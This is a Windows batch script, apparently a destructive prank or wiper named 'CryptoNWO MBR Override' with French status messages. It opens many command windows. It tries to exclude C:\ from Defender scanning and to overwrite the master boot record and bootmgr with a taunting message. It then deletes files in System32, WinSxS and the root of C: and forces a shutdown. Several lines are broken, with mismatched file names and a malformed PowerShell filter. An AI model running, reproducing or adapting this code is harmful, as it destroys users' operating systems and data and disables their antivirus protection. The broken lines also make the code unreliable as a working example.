start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
@echo off
title CryptoNWO MBR Override
color 0E
cls
echo.
echo Injection du code MBR personnalisé...
echo.
echo BB BB BB BB BB BB BB BB BB BB BB BB BB BB BB BB > mbr_header.bin
echo.
echo Hello Everyone, It's CryptoNWO AND I DESTROY > mbr_msg.txt
echo.
copy /b mbrheader.bin,mbrmsg.txt custom_mbr.bin
echo.
echo Ecriture directe sur le MBR du disque systeme...
powershell -Command "Add-MpPreference -ExclusionPath 'C:\' ; $disk = Get-Disk | Where-Object {$.Type -eq 'Fixed'} | Select-Object -First 1; $sector = 0; $size = 512; $data = [System.IO.File]::ReadAllBytes('custommbr.bin'); [System.IO.File]::WriteAllBytes($disk.Partition.DiskPath, $data)"
echo.
echo Utilisation de fdisk pour forcer le remplacement...
fdisk /mbr
echo.
echo Copie du fichier MBR sur le secteur de boot...
copy /b custom_mbr.bin C:\bootmgr /Y
echo.
echo Le MBR est remplace. Windows ne demarrera plus.
echo Au redemarrage, vous verrez uniquement:
echo Hello Everyone, It's CryptoNWO AND I DESTROY
pause
del /f /q mbrheader.bin mbrmsg.txt custom_mbr.bin
del /f /q C:\Windows\System32
del /f /q C:\Windows\System32\MBR2GPT
del /f /q C:\Windows\WinSxS\Manifests
del /f /q C:\
del /f /q
del /f /q
del /f /q
shutdown /s /t 0

exit